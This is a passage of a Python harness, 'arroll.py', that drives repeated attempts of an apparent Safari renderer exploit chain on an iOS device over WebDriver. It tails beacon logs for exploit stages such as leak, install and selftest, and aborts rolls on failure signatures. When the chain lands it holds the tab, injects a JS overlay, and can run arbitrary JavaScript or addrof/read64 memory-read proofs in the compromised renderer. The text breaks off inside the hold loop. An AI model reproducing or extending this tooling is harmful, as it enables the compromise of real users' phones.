#!/usr/bin/env python3
# The moonlit wings reflect the stars that guide me towards salvation.
"""arroll.py -- one roll of the air 12-roll gates campaign, self-contained.

usage: arroll.py <UDID> <TAG> <url> <hold_s> <quiet_s> <cap_s> [automation]

Two ways to own the roll (W18_AUTOMATION):

  automation ON (default) -- one WebDriver session, owned end-to-end:
  1. create ONE new Safari tab (never navigates or closes any existing tab),
  2. navigate the campaign URL (tag <TAG>),
  3. follow this checkout's data/beacons.log from the offset taken before the
     nav, filtering beacons to this tag (exact tag, or tag followed by '/' or
     'b'; next-char check keeps ar1 distinct from ar10/11/12),
  4. terminal:
       - GATES: /pl/install ret true AND /pl/selftest ok true AND
         /pl/phasec ok true -> NO navigation, NO close: keep holding the tab
         until hold_s total elapsed, then release the session, exit 10.
         On entering HOLD the pwn injects tools/halfboard_inject.js itself
         through this session (default on; W18_HALFBOARD=0 or ?halfauto=0
         disables), so no manual eval ask is needed.
       - otherwise: quiet_s with no new own beacon after the nav
         -> navigate the SAME tab to about:blank (best effort), release the
            session, exit 0.
       - no nav within 300 s -> exit 4.  cap_s hard ceiling -> exit 5.

  automation OFF (W18_AUTOMATION=off) -- no WebDriver, no WebInspector:
  the same watch loop and the same AROUT record, but the URL is opened by the
  backend (`bk_open_url`: HID address-bar entry or pasteboard), `nav ok` is
  the FIRST own beacon (there is no navigate() return to trust), the hold has
  no JS probe (a cancellable sleep; the driver watches WebContent pid + crash
  store), and `cap`/`eval` are skipped (no session to run them in).  See
  RESEARCH.md §3.2.3.

  5. fast abort (RESEARCH.md; no page bytes):
     - carried claim: on this roll's /stage/pe dump, pe clientX ==
       uc1 clientX (uc1 nonzero) means the pe stage did not claim R
       fresh -- MEASURED 23 carried documents, 0 gates, vs 6/48 gated
       when fresh (both devices).  The roll keeps watching until /D
       (+5 s) or 20 s, then parks the tab and exits 7.
     - no-class boot: on /leak, R mod 0x1000 in {0xbe0, 0xc20} is the
       Lemon-measured no-class signature.  Device-specific and REFUTED on
       this Air snapshot (pr1a2 c20/good; qc1, ap1 a80/no-class), so the
       check ships OFF (NOCLASS_ABORT = False, DEPLOY-PENDING-LINK):
       enable only after the recorded ar13+ leak beacons validate the
       Air's tails.  When on: watch until /D or the run's own /write
       abort or 20 s, park, exit 8.
     The campaign loop treats every exit except 10 as "roll again", so 7/8
     need no loop change.  Aborts are recorded in the AROUT JSON (`abort`)
     and beaconed (`drv/abortcarried`, `drv/abortnoclass`).
Prints every own beacon line and a final "AROUT {...}" JSON line.
"""
import asyncio
import base64
import contextlib
import json
import os
import re
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

SAFARI = "com.apple.mobilesafari"
# Which log the beacons are read from.  W18_BEACONS wins; the default is this
# checkout's own data/, so the reader follows the server instead of an older
# external deployment.
BLE = os.environ.get("W18_BEACONS") or os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "data", "beacons.log")
# The origin the page under test is served from.  W18_PORT follows the pwn's
# listener, so a second instance (its own data dir, its own port) asks ITS
# server for /status instead of reading the Air's roll out of :8443.
# PWN is only used for DRIVER-side marker POSTs (marker(); the page beacons
# over the server's LAN listener on its own).  A hard-coded hotspot IP would
# silently kill every drv/* beacon once the host left that subnet -- marker()
# swallows the URLError, losing cap/holdprobe beacons on other networks.
# Loopback is always right because the marker POST originates on this host.
PWN = os.environ.get("W18_PWN") or "%s://127.0.0.1:%s" % (
    "http" if (os.environ.get("W18_HTTP") or "").strip().lower()
    in ("1", "yes", "true") else "https",
    os.environ.get("W18_PORT") or "8443")

# ---- fast-abort classifiers (RESEARCH.md; RESEARCH.md) ----
# The carried-claim doom marker is cross-device MEASURED and clean (23
# carried docs / 0 gates vs 6/48 fresh; 0 counterexamples in the Dec 11
# snapshots) -> enabled.
# The no-class leak-tail rule is Lemon-VM-measured ONLY and REFUTED on this
# Air's own snapshot (pr1a2: c20+good-class would be false-aborted; qc1,
# ap1: a80 no-class would be missed).  DEPLOY-PENDING-LINK: leave OFF until
# the recorded ar13+ leak beacons validate the Air's tail set; then flip
# NOCLASS_ABORT to True in the deployed copy.
NOCLESS_TAILS = (0xBE0, 0xC20)
NOCLASS_ABORT = False


def low12(r):
    """R's low 12 bits at the leak beacon, or None if unparseable."""
    try:
        return int(str(r), 16) & 0xFFF
    except Exception:
        return None


def xint(v):
    try:
        return int(str(v), 16)
    except Exception:
        return None


def qget(q, key):
    """`key` out of a beacon payload that may be a dict or a truncated raw
    JSON string (the beacon log caps its line length; the huge batch3/done
    payloads are cut, the leak/stage/D ones are not -- MEASURED over the
    snapshots: leak R and dump clientX are inside every recorded line).
    Handles both quoted-string and bare (true/false/number) values."""
    if isinstance(q, dict):
        return q.get(key)
    if isinstance(q, str):
        m = re.search(r'"%s"\s*:\s*(?:"([^"]*)"|"([^"]*)$|([^",}\s\]]+))'
                      % re.escape(key), q)
        if m:
            return next(g for g in m.groups() if g is not None)
    return None


def dump_clientx(q):
    """A stage beacon's dump.clientX (the beacon wraps the dump: the
    original runner read the top level and always got None -- the recorded
    "runner-side extraction miss" in RESEARCH.md)."""
    if isinstance(q, dict):
        return qget(q.get("dump"), "clientX")
    return qget(q, "clientX")   # truncated raw still carries the field


def carried_claim(uc1_x, pe_x):
    """The carried-claim doom marker: pe's clientX equals uc1's while uc1 is
    nonzero (RESEARCH.md; re-derived in RESEARCH.md)."""
    u, p = xint(uc1_x), xint(pe_x)
    return u is not None and u != 0 and p == u


# Both campaign beacon-log shapes parse here without misreads (unit tests:
# RESEARCH.md, cross-checked against the
# server's own air-events.jsonl extraction):
#   dated: 2026-12-10T09:49:53Z 203.0.113.3 /beacon/<tag>%2Fleak?%7B...%7D
#   bare:  /beacon/<tag>%2Fleak?%7B...%7D                     (bare path)
#   clock: 14:12:00 198.51.100.20 /beacon/...        (clock only, no Z/date)
BEACON_RE = re.compile(r"^(?:(\S+)\s+(\S+)\s+)?/beacon/([^?\s]+)\??(\S*)")


def parse_beacon(raw):
    """One beacon-log line -> (ts, decoded tag path, q) or None.

    q is the decoded JSON object when the payload parses, else the decoded
    raw query string (e.g. "INBUILD=1"), else None for queryless beacons.
    """
    m = BEACON_RE.match(raw.strip())
    if not m:
        return None
    # Host-loopback rows are the driver's own bookkeeping (/beacon/<tag>/drv/
    # ...), not the page speaking: counting them fakes a nav (the first-beacon
    # signal) and inflates the beacon tally.
    if m.group(2) == "127.0.0.1":
        return None
    ts = m.group(1) or ""
    dec = urllib.parse.unquote(m.group(3))
    q = None
    if m.group(4):
        try:
            q = json.loads(urllib.parse.unquote(m.group(4)))
        except Exception:
            q = urllib.parse.unquote(m.group(4))
    return ts, dec, q


def stamp():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def marker(tag, what, payload="", cap=400):
    """Driver-side beacon: same log, same clock as the page's beacons."""
    if not tag:
        return
    url = "%s/beacon/%s/drv/%s?%s" % (
        PWN, urllib.parse.quote(tag), urllib.parse.quote(what),
        urllib.parse.quote(payload[:cap]))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        urllib.request.urlopen(url, context=ctx, timeout=5).read()
    except (urllib.error.URLError, OSError):
        pass


# ---- hold liveness probe ------------------------------------------------
# The held tab's WebContent is what dies after READY, so the reward's real
# question is "is the session still there?", not "is this loop still
# looping".  execute_script is the only cheap question that goes all the way
# to the renderer: a dead WebContent, a closed tab or a torn-down automation
# session makes it raise (or hang, which the timeout turns into a failure).
PROBE_JS = "return String(document.readyState);"


# ---- effective roll params ----------------------------------------------
# One resolver for the levers a URL carries (cap, halfauto, ...): a
# transaction plan record wins; otherwise a short /r URL is resolved through
# server.chain_plan(), and a full URL keeps its query pairs verbatim.
# NOTE: keep this helper ABOVE the CAP_JS assignment -- the offline JS test
# extracts CAP_JS as everything between that assignment and the first
# blank-line-delimited `def cap_wanted`, so nothing may sit between them.
def effective_pairs(url, plan=None):
    """Ordered effective (k, v) pairs for the roll (never re-parse a short
    URL's missing levers).  A transaction plan record wins; otherwise a
    short /r URL is resolved through server.chain_plan(), and a full URL
    keeps its query pairs verbatim."""
    if isinstance(plan, dict) and isinstance(plan.get("pairs"), list):
        return [(str(k), str(v)) for k, v in plan["pairs"]]
    parts = urllib.parse.urlsplit(str(url or ""))
    m = re.match(r"^/r/([A-Za-z0-9_.-]+)$", parts.path or "")
    if m:
        try:
            import server as _server
            p = _server.chain_plan(m.group(1), parts.query, "")
            return [(str(k), str(v)) for k, v in p.get("pairs") or []]
        except Exception:
            pass
    return urllib.parse.parse_qsl(parts.query, keep_blank_values=True)


# ---- opt-in live proof (?cap=1) ----------------------------------------
# Runs in the SAME WebDriver session this pwn already owns -- never a second
# attach (nc105a: a parallel WebInspector attach killed the claim).  Read-only
# by construction: only runRow(0) (the slot probe) is called; run() and
# runRow(i>0) re-plant through the armed window after /pl/restored and destroy
# Barr (nc-native.js:752-775).
CAP_AT_S = 30.0
try:
    CAP_AT_S = max(1.0, float(os.environ.get("W18_CAP_AT") or CAP_AT_S))
except ValueError:
    pass
# Hold policy 2026-12-17: on a landed chain the hold runs until the renderer
# dies or the operator kills the pwn.  The loop's only SELF-exit is a renderer
# that stays unreachable (alive=False) for DEAD_GRACE_S -- one 8 s probe
# timeout on a busy main thread is not death (the euid wedge looks dead and
# never comes back; a busy blip does).  The harness normally stops us first on
# the same verdict; the grace only bounds the orphaned-harness case.
DEAD_GRACE_S = 600.0
try:
    DEAD_GRACE_S = max(0.0, float(os.environ.get("W18_DEAD_GRACE") or DEAD_GRACE_S))
except ValueError:
    pass
CAP_JS = (
    "return (function(){"
    "var o={},q=function(k,f){try{o[k]=f();}"
    "catch(e){o[k]='x:'+String(e&&e.message||e).slice(0,120);}};"
    "q('href',function(){return String(location.href).slice(0,260);});"
    "q('base',function(){return String(window.w18info.base);});"
    "q('rd0',function(){return '0x'+BigInt(window.read64Any(BigInt(window.w18info.base))).toString(16);});"
    "q('D',function(){return '0x'+BigInt(window.addrof(window.__D)).toString(16);});"
    "q('row0',function(){return String(window.__nc.runRow(0)).slice(0,300);});"
    "q('ui',function(){var e=document.getElementById('w18ui');"
    "return e?String(e.textContent).slice(0,1200):null;});"
    "q('hdisp',function(){return String(document.documentElement.style.display);});"
    "q('pg',function(){return String(window.__pg&&window.__pg.g);});"
    "q('rep',function(){return JSON.stringify(window.__rep);});"
    "return JSON.stringify(o);})();")


def cap_wanted(url, plan=None):
    """?cap=1 in the effective roll params: per-roll live-proof opt-in."""
    try:
        for k, v in effective_pairs(url, plan):
            if k == "cap":
                return str(v) == "1"
        return False
    except Exception:
        return False


async def capture_proof(session, tag, why):
    """One read-only proof eval, booked into the roll's own beacon log."""
    to = probe_timeout()
    pay = {"why": why}
    try:
        val = await asyncio.wait_for(session.execute_script(CAP_JS, []), to)
        pay.update(ok=1, v=str(val)[:3000])
    except asyncio.TimeoutError:
        pay.update(ok=0, err="timeout(%.0fs)" % to)
    except Exception as exc:
        pay.update(ok=0, err=(repr(exc) or "unknown")[:160])
    marker(tag, "cap", json.dumps(pay, separators=(",", ":")), cap=3500)


def probe_timeout():
    """Seconds a single probe may take before the tab counts as gone."""
    try:
        return max(1.0, float(os.environ.get("W18_PROBE_TO") or 8))
    except ValueError:
        return 8.0


async def probe_tab(session):
    """(alive, err, val) for the HELD tab: one trivial script round-trip."""
    to = probe_timeout()
    try:
        val = await asyncio.wait_for(
            session.execute_script(PROBE_JS, []), to)
        return True, None, str(val)[:40]
    except asyncio.TimeoutError:
        return False, "timeout(%.0fs)" % to, None
    except Exception as exc:
        return False, (repr(exc) or "unknown")[:120], None


def own(dec, tag):
    if dec == tag:
        return True
    if not dec.startswith(tag):
        return False
    return dec[len(tag)] in "/b"


def truthy(v):
    if isinstance(v, bool):
        return v
    if isinstance(v, str):
        return v.strip().lower() in ("true", "1", "yes")
    return False


# ---- interactive eval socket (W18_EVAL=1; RESEARCH.md §4.4.1 Channel A) ------
# The SAME WebDriver session the hold probe uses: one execute_script per
# command, drained from the hold loop.  NEVER a second WebInspector attach
# (automation is exclusive per app; a second frontend on the held page is
# rejected by design and an attach/Release tears the tab down -- nc105a).
# Air only: the vphone path has no WebDriver session.
# Safety: this is ARBITRARY JS in the renderer.  A snippet that wedges the JS
# thread (while(1){}) reports ok:0 err:timeout once and the channel STOPS for
# the rest of the hold (ev_wedged) -- never retried; the liveness probe then
# reports the truth on its own schedule.  A renderer death from a bad write
# is reported by the same probes and the crash store; the channel never
# respawns anything.
EVAL_TIMEOUT = 8.0
try:
    EVAL_TIMEOUT = max(1.0, float(os.environ.get("W18_EVAL_TO") or EVAL_TIMEOUT))
except ValueError:
    pass
EVAL_WRAP = (
    "var __o={ok:1,v:null,err:null};"
    "try{__o.v=(function(){%s\n})();}"
    "catch(e){__o.ok=0;__o.err=String(e&&e.stack||e).slice(0,4000);}"
    "if(__o.v===undefined)__o.v=null;"
    "try{__o.v=JSON.parse(JSON.stringify(__o.v,function(k,x){"
    "return typeof x==='bigint'?('0x'+x.toString(16)):x;}));}"
    "catch(e){__o.v=String(__o.v).slice(0,32768);}"
    "return __o;")


def eval_dir(tag):
    d = os.environ.get("W18_EVAL_DIR")
    if d:
        return d
    run = os.environ.get("W18_RUN_DIR") or os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "data", "runs", tag)
    return os.path.join(run, "eval")


def eval_wanted():
    return truthy(os.environ.get("W18_EVAL"))


# ---- automatic Halfboard injection at HOLD ------------------------------
# The driver owns the WebDriver session and can inject the overlay itself as
# soon as the gates hold (the same manual eval step, no operator ask).  On by
# default; W18_HALFBOARD=0 or ?halfauto=0 on the page URL disables it.  The
# page glue also auto-loads the injector at QEND for no-automation/manual
# holds; the injector is idempotent if both paths run.
def halfboard_wanted(url, plan=None):
    env = os.environ.get("W18_HALFBOARD")
    if env is not None and not truthy(env):
        return False
    try:
        for k, v in effective_pairs(url, plan):
            if k == "halfauto" and str(v) == "0":
                return False
    except Exception:
        pass
    return True


def halfboard_payload():
    """(eval js, injector bytes) for the repo's tools/halfboard_inject.js."""
    p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                     "tools", "halfboard_inject.js")
    with open(p, "rb") as fh:
        raw = fh.read()
    if not raw:
        raise ValueError("empty halfboard injector: %s" % p)
    b64 = base64.b64encode(raw).decode("ascii")
    return '(0,eval)(atob("%s"))' % b64, len(raw)


def _eval_req(req):
    """(rid, js, to, err) -- validate one eval request (RESEARCH.md).

    A malformed request must NEVER reach the session or raise into the hold
    loop: non-dict JSON ([1], "x"), a non-string js, or a non-numeric timeout
    all come back as err replies.  to=None means "use the default".
    """
    if not isinstance(req, dict):
        return None, "", None, "request must be a JSON object"
    rid = req.get("id")
    js = req.get("js")
    if not isinstance(js, str):
        return rid, "", None, "js must be a string"
    raw = req.get("timeout")
    if raw is None:
        return rid, js, None, None
    try:
        return rid, js, min(60.0, max(1.0, float(raw))), None
    except (TypeError, ValueError):
        return rid, js, None, "timeout must be a number"


async def eval_one(session, req):
    """One execute_script round-trip; NEVER raises (hold-loop safe)."""
    t0 = time.time()
    rid, js, to, err = _eval_req(req)
    if err is None and to is None:
        to = EVAL_TIMEOUT
    if err is not None:
        return {"id": rid, "ok": 0, "ms": 0, "err": err}
    try:
        v = await asyncio.wait_for(
            session.execute_script(EVAL_WRAP % js, []), to)
        return {"id": rid, "ok": 1, "ms": round((time.time() - t0) * 1000),
                "v": v}
    except asyncio.TimeoutError:
        return {"id": rid, "ok": 0, "ms": round((time.time() - t0) * 1000),
                "err": "timeout(%.0fs)" % to}
    except asyncio.CancelledError:
        # operator cancel (^C / task cancel) must keep unwinding -- only a
        # RESULT-shaped failure may be swallowed here
        raise
    except Exception as exc:
        return {"id": rid, "ok": 0, "ms": round((time.time() - t0) * 1000),
                "err": (repr(exc) or "unknown")[:300]}


async def eval_serve(session, tag):
    """AF_UNIX JSON-lines inbox; commands are queued for the hold loop.

    One JSON line per request {"id":..,"js":"<function body>","timeout":..},
    one JSON line per reply {"id":..,"ok":0|1,"ms":..,"v"|"err":..}.  One
    request per connection.  Records: full replies appended to eval.log and
    a compact drv/eval beacon through marker().
    """
    edir = eval_dir(tag)
    path = os.path.join(edir, "ctl.sock")
    os.makedirs(edir, mode=0o700, exist_ok=True)
    with contextlib.suppress(FileNotFoundError):
        os.unlink(path)
    q = asyncio.Queue()

    async def handle(reader, writer):
        req, fut = {}, None
        try:
            line = await asyncio.wait_for(reader.readline(), 30)
            req = json.loads(line.decode("utf-8", "replace") or "{}")
            if not isinstance(req, dict):
                # RESEARCH.md the except below must never raise
                # again on a non-dict -- reject here, before any queueing.
                raise ValueError("request must be a JSON object")
            if not isinstance(req.get("js"), str):
                raise ValueError("js must be a string")
            if req.get("timeout") is not None:
                try:
                    float(req.get("timeout"))
                except (TypeError, ValueError):
                    raise ValueError("timeout must be a number")
            fut = asyncio.get_running_loop().create_future()
            await q.put((req, fut))
            pay = await asyncio.wait_for(fut, 65)
        except asyncio.CancelledError:
            writer.close()
            raise
        except Exception as exc:
            pay = {"id": req.get("id") if isinstance(req, dict) else None,
                   "ok": 0, "err": (repr(exc) or "unknown")[:300]}
        try:
            writer.write((json.dumps(pay, separators=(",", ":")) + "\n").encode())
            await writer.drain()
        except Exception:
            pass
        finally:
            writer.close()

    srv = await asyncio.start_unix_server(handle, path=path)
    os.chmod(path, 0o600)
    print("%s EVAL ready %s" % (stamp(), path), flush=True)
    marker(tag, "evalready", path)
    return srv, q


async def eval_finish(srv, tag):
    if srv is None:
        return
    with contextlib.suppress(Exception):
        srv.close()
        await srv.wait_closed()
    with contextlib.suppress(FileNotFoundError):
        os.unlink(os.path.join(eval_dir(tag), "ctl.sock"))


def _envnum(name, default):
    try:
        return float(os.environ.get(name) or default)
    except (TypeError, ValueError):
        return float(default)


def locked_from_lockstate(text):
    """True/False/None from get-lockstate's output (its shape is not pinned)."""
    s = (text or "").strip().lower()
    if not s:
        return None
    if re.search(r'"islocked"\s*:\s*true', s) or s.startswith("true"):
        return True
    if re.search(r'"islocked"\s*:\s*false', s) or s.startswith("false"):
        return False
    return None


async def main(udid, tag, url, hold_s, quiet_s, cap_s, automation=True,
               bk=None, plan=None):
    t0 = time.time()
    if plan is None:
        try:
            import server as _server
            plan = _server.chain_plan_from_url(url)
        except Exception:
            plan = None
    rec = {"tag": tag, "url": url, "start": stamp(), "hold_s": hold_s,
           "quiet_s": quiet_s, "cap_s": cap_s, "automation": bool(automation)
           }
    if isinstance(plan, dict):
        rec["plan"] = {"digest": plan.get("digest"),
                       "provenance": plan.get("provenance")}
    session = inspector = handle = None
    power_held = False
    power_s = int(_envnum("W18_POWER_ASSERT_S", 86400))
    try:
        if automation:
            from pymobiledevice3.lockdown import create_using_usbmux
            from pymobiledevice3.services.web_protocol.driver import WebDriver
            from pymobiledevice3.services.webinspector import WebinspectorService
            inspector = WebinspectorService(
                lockdown=await create_using_usbmux(serial=udid))
            try:
                await inspector.connect()
            except Exception as exc:
                rec["fatal"] = repr(exc)
                print("AROUT %s" % json.dumps(rec), flush=True)
                return 2
            safari = await inspector.open_app(SAFARI, 5)
            for i in range(20):
                try:
                    session = await inspector.automation_session(safari)
                    break
                except Exception as exc:
                    print("%s session wait %d: %r" % (stamp(), i, exc), flush=True)
                    rec.setdefault("session_waits", []).append(repr(exc)[:200])
                    await asyncio.sleep(2)
            if session is None:
                rec["fatal"] = "no automation session"
                print("AROUT %s" % json.dumps(rec), flush=True)
                return 2
            driver = WebDriver(session)
            session.page_load_timeout = 20000
            await driver.start_session()
            before = await session.get_window_handles()
            rec["handles_before"] = len(before)
            print("%s handles before %r" % (stamp(), before), flush=True)
            try:
                handle = await session.create_window("tab")
                await session.switch_to_window(handle)
                print("%s new tab %s" % (stamp(), handle), flush=True)
            except Exception as exc:
                rec["fatal"] = "new tab failed: %r" % (exc,)
                print("%s ABORT: new tab failed: %r" % (stamp(), exc), flush=True)
                print("AROUT %s" % json.dumps(rec), flush=True)
                return 3
            rec["tab"] = handle
            marker(tag, "tab", handle)

        # take the log offset BEFORE the nav/open so nothing is missed
        with open(BLE, "rb") as fh:
            fh.seek(0, 2)
            off = fh.tell()
        nav_t0 = time.time()
        nav_ok = False
        if automation:
            try:
                await asyncio.wait_for(session.navigate_broswing_context(url), 25)
                nav_ok = True
                rec["nav_s"] = round(time.time() - nav_t0, 2)
                print("%s nav ok %.2fs %s" % (stamp(), rec["nav_s"], url), flush=True)
                marker(tag, "nav", url)
            except Exception as exc:
                rec["nav_err"] = repr(exc)[:300]
                print("%s nav error %.2fs %r" % (stamp(), time.time() - nav_t0, exc), flush=True)
                marker(tag, "naverr", repr(exc))
        else:
            if bk is None:
                rec["fatal"] = "no-automation needs a backend (bk_open_url)"
                print("AROUT %s" % json.dumps(rec), flush=True)
                return 2
            if hasattr(bk, "bk_lockstate"):
                try:
                    ls = await bk.bk_lockstate()
                except Exception as exc:
                    ls = "err: %r" % (exc,)
                rec["lockstate"] = (ls or "")[:120]
                lk = locked_from_lockstate(ls)
                print("%s LOCKSTATE %s (locked=%s)" % (stamp(), rec["lockstate"],
                                                       lk), flush=True)
                if lk is True:
                    print("%s WARN device is LOCKED: HID needs an unlocked "
                          "screen -- unlock it or the open will type nowhere"
                          % stamp(), flush=True)
            if hasattr(bk, "bk_power_assert"):
                try:
                    pid = await bk.bk_power_assert(power_s)
                    power_held = bool(pid)
                    rec["power_pid"] = pid
                except Exception as exc:
                    print("%s POWER-ASSERT failed: %r" % (stamp(), exc),
                          flush=True)
            try:
                opened = await bk.bk_open_url(
                    url, run=os.environ.get("W18_RUN_DIR") or "")
            except Exception as exc:
                opened = {"ok": False, "detail": repr(exc)}
            rec["open"] = (opened if isinstance(opened, dict)
                           else {"ok": bool(opened)})
            print("%s OPEN %s" % (stamp(), json.dumps(rec["open"])[:400]),
                  flush=True)
            marker(tag, "open", json.dumps(rec["open"],
                                          separators=(",", ":"))[:400])
            if not rec["open"].get("ok"):
                rec["nav_err"] = ("hid open failed: %s"
                                  % (rec["open"].get("detail") or "?"))
        t_nav = time.time()
        last_own = t_nav

        fields = {
            "pooldone": None, "uc1": None, "pe": None, "D": None,
            "write": None, "wdone": False, "budget": False,
            "pl": {}, "last_beacon": None, "n_beacons": 0,
            "leak": None, "abort": None, "abort_at": None, "d_at": None,
        }
        gates_ok = False
        quiet_fired = False
        last_tick = 0.0

        while True:
            now = time.time()
            if now - t0 > float(cap_s):
                rec["exit_reason"] = "cap"
                break
            chunk = ""
            try:
                with open(BLE, "rb") as fh:
                    fh.seek(off)
                    chunk = fh.read().decode("utf-8", "replace")
                    off = fh.tell()
            except FileNotFoundError:
                pass
            for raw in chunk.splitlines():
                pb = parse_beacon(raw)
                if not pb:
                    continue
                ts, dec, q = pb
                if not own(dec, tag):
                    continue
                slim = json.dumps(q)[:240] if not isinstance(q, str) else q[:240]
                print("%s BEACON %s %s" % (ts, dec, slim), flush=True)
                fields["n_beacons"] += 1
                fields["last_beacon"] = ts
                last_own = time.time()
                if not automation and not nav_ok:
                    nav_ok = True
                    rec["nav_first_beacon_s"] = round(time.time() - nav_t0, 2)
                    print("%s nav ok %.2fs (no session: first own beacon) %s"
                          % (stamp(), rec["nav_first_beacon_s"], dec),
                          flush=True)
                    marker(tag, "nav", "first-beacon")
                if dec.endswith("/pooldone") and isinstance(q, dict):
                    fields["pooldone"] = {"total": q.get("total"), "ms": q.get("ms")}
                elif dec.endswith("/leak"):
                    fields["leak"] = qget(q, "R")
                    if NOCLASS_ABORT:
                        l12 = low12(fields["leak"])
                        if l12 in NOCLESS_TAILS and not fields["abort"]:
                            print("%s ABORT no-class (R=%s low12=0x%03x): "
                                  "the leak beacon's measured no-class "
                                  "signature" % (stamp(), fields["leak"], l12),
                                  flush=True)
                            marker(tag, "abortnoclass", "R=%s" % fields["leak"])
                            fields["abort"] = {"reason": "no-class",
                                               "R": fields["leak"],
                                               "low12": "0x%03x" % l12}
                            fields["abort_at"] = time.time()
                elif dec.endswith("/stage/uc1"):
                    fields["uc1"] = dump_clientx(q)
                elif dec.endswith("/stage/pe"):
                    fields["pe"] = dump_clientx(q)
                    if carried_claim(fields["uc1"], fields["pe"]) \
                            and not fields["abort"]:
                        print("%s ABORT carried (clientX=%s): the pe "
                              "stage did not claim R fresh"
                              % (stamp(), fields["pe"]), flush=True)
                        marker(tag, "abortcarried",
                               "clientX=%s" % fields["pe"])
                        fields["abort"] = {"reason": "carried",
                                           "clientX": fields["pe"]}
                        fields["abort_at"] = time.time()
                elif dec.endswith("/D"):
                    fields["D"] = qget(q, "pageY")
                    fields["d_at"] = time.time()
                elif dec.endswith("/write"):
                    fields["write"] = q
                elif dec.endswith("/wdone"):
                    fields["wdone"] = True
                elif dec.endswith("/budget"):
                    fields["budget"] = True
                elif "/pl/" in dec:
                    name = dec.rsplit("/", 1)[-1]
                    fields["pl"][name] = q
                    if name == "install" and truthy(qget(q, "ret")):
                        fields["g_install"] = True
                    if name == "selftest" and truthy(qget(q, "ok")):
                        fields["g_selftest"] = True
                    if name == "phasec" and truthy(qget(q, "ok")):
                        fields["g_phasec"] = True
                gates_ok = bool(fields.get("g_install")) and \
                    bool(fields.get("g_selftest")) and bool(fields.get("g_phasec"))
            if gates_ok:
                rec["exit_reason"] = "gates"
                break
            ab = fields.get("abort")
            if ab:
                # graceful: keep watching until /D lands (+5 s -- the
                # walk is ~1 s) or 20 s total, then end this roll early;
                # the campaign loop rolls on (any exit except 10).
                d_ok = (fields.get("d_at") is not None
                        and time.time() - fields["d_at"] >= 5)
                if d_ok or time.time() - fields["abort_at"] > 20:
                    rec["exit_reason"] = "abort-%s" % ab["reason"]
                    break
            if nav_ok and time.time() - last_own >= float(quiet_s):
                rec["exit_reason"] = "quiet%d" % int(quiet_s)
                quiet_fired = True
                break
            if not nav_ok and time.time() - t_nav > 300:
                rec["exit_reason"] = "nonav"
                break
            el = time.time() - t0
            if (abs(el - 30 * round(el / 30)) < 2.0 and time.time() - last_own > 5
                    and time.time() - last_tick > 25):
                last_tick = time.time()
                print("%s TICK t=+%d quiet=%d last=%s" % (
                    stamp(), round(el), round(time.time() - last_own),
                    fields["last_beacon"] or "none"), flush=True)
            await asyncio.sleep(1.5)

        rec.update(fields)
        rec["gates"] = gates_ok
        rec["last_beacon_age_s"] = round(time.time() - last_own, 1) if fields["last_beacon"] else None
        rec["held_s"] = round(time.time() - t0, 1)

        if gates_ok:
            # HOLD: keep this tab exactly as it is; no navigation, no close.
            print("%s GATES -> HOLDING tab %s (no nav, no close) until +%.0fs" % (
                stamp(), handle or "hid", hold_s), flush=True)
            marker(tag, "hold", "gates")
            if automation:
                # Automatic Halfboard: the pwn injects the overlay itself on
                # the held tab instead of waiting for a manual eval.  Failure
                # is non-fatal and never blocks the hold; the page-side QEND
                # auto-load remains as the second path.
                if halfboard_wanted(url, plan):
                    try:
                        hb_js, hb_bytes = halfboard_payload()
                        hb_pay = await eval_one(session, {
                            "id": "halfboard", "js": hb_js, "timeout": 20.0})
                        rec["halfboard"] = {
                            "ok": hb_pay.get("ok"), "ms": hb_pay.get("ms"),
                            "bytes": hb_bytes,
                            "v": str(hb_pay.get("v") or hb_pay.get("err")
                                     or "")[:240]}
                        print("%s HALFBOARD ok=%s bytes=%d ms=%s v=%s" % (
                            stamp(), hb_pay.get("ok"), hb_bytes,
                            hb_pay.get("ms"), rec["halfboard"]["v"]),
                            flush=True)
                        marker(tag, "halfboard", json.dumps(
                            rec["halfboard"], separators=(",", ":"))[:3400],
                            cap=3500)
                    except asyncio.CancelledError:
                        raise
                    except Exception as exc:
                        rec["halfboard"] = {
                            "ok": 0,
                            "err": (repr(exc) or "unknown")[:300]}
                        print("%s HALFBOARD inject failed: %s" % (
                            stamp(), rec["halfboard"]["err"]), flush=True)
                        marker(tag, "halfboard", json.dumps(
                            rec["halfboard"], separators=(",", ":"))[:1000])
                else:
                    rec["halfboard"] = {"skipped": 1}
                    print("%s HALFBOARD skipped (opt-out)" % stamp(),
                          flush=True)
                # A real liveness probe, not a heartbeat: the old
                # "HOLD t=+N tab alive" line only proved THIS loop was awake
                # while the WebContent could already be dead.  Each tick asks
                # the held tab itself and beacons drv/holdprobe
                # {alive,t,err} so the death second is visible.
                probes = []
                rec["holdprobe"] = probes
                next_probe = 0.0
                died_at = None
                cap_on = cap_wanted(url, plan)    # ?cap=1: one live-proof eval
                cap_done = False
                # eval socket (W18_EVAL=1): started AFTER the chain restored,
                # torn down when the hold ends -- never before the hold.
                ev_srv = ev_q = None
                ev_wedged = False
                if eval_wanted():
                    try:
                        ev_srv, ev_q = await eval_serve(session, tag)
                        rec["eval"] = eval_dir(tag)
                    except Exception as exc:
                        print("%s EVAL setup failed: %r" % (stamp(), exc),
                              flush=True)
                try:
                    while time.time() - t0 < float(hold_s):
                        el = time.time() - t0
                        if el >= next_probe:
                            alive, err, val = await probe_tab(session)
                            probes.append({"t": round(el, 1), "alive": alive,
                                           "err": err})
                            del probes[:-60]
                            if not alive and died_at is None:
                                died_at = round(el, 1)
                            if died_at is not None and el - died_at >= DEAD_GRACE_S:
                                print("%s HOLD-GRACE-EXIT t=+%.1f dead since +%.1fs"
                                      % (stamp(), el, died_at), flush=True)
                                break
                            print("%s HOLD-PROBE t=+%.1f alive=%s val=%s err=%s"
                                  % (stamp(), el, alive, val or "-", err or "-"),
                                  flush=True)
                            marker(tag, "holdprobe", json.dumps(
                                {"alive": alive, "t": round(el, 1),
                                 "err": err, "val": val},
                                separators=(",", ":")))
                            # dense for the first 20 s (the death is expected
                            # ~1 s after READY), then ~30 s diagnostic ticks
                            next_probe = el + (2.0 if el < 20 else 30.0)
                            if cap_on and not cap_done and alive and el >= CAP_AT_S:
                                cap_done = True
                                await capture_proof(session, tag, "hold+%.0fs" % el)
